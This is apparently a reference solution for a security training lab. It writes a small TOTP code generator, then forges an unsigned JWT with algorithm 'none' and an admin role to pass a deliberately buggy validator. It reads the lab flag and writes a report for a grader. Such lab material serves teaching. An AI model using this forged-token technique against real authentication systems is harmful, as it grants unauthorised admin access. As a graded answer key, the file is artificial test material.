# M05-L03 İstinad Həll (Solution)

```bash
cat <<'PY' > /workspace/totp_demo.py
import base64, hashlib, hmac, struct, time

def totp(secret_b32: str, ts: int | None = None) -> str:
    key = base64.b32decode(secret_b32.upper())
    counter = int((ts or time.time()) // 30)
    msg = struct.pack(">Q", counter)
    digest = hmac.new(key, msg, hashlib.sha1).digest()
    offset = digest[-1] & 0x0F
    code = (struct.unpack(">I", digest[offset:offset+4])[0] & 0x7FFFFFFF) % 1_000_000
    return f"{code:06d}"

if __name__ == "__main__":
    print(totp("JBSWY3DPEHPK3PXP"))
PY

python3 - <<'PY'
import base64, json, sys
sys.path.insert(0, "/lab/fixtures")
from jwt_validator import verify_jwt_buggy
from pathlib import Path

def b64u(obj):
    return base64.urlsafe_b64encode(json.dumps(obj).encode()).decode().rstrip("=")

forged = f"{b64u({'alg':'none','typ':'JWT'})}.{b64u({'sub':'student','role':'admin'})}."
claims = verify_jwt_buggy(forged)
assert claims["role"] == "admin"
flag = json.loads(Path("/lab/fixtures/jwt_lab.json").read_text())["flag"]

Path("/workspace/jwt_report.json").write_text(json.dumps({
    "vuln_reason": "alg_none_accepted",
    "forged_token": forged,
    "flag": flag,
}, indent=2))
PY
python3 /lab/verify.py
```
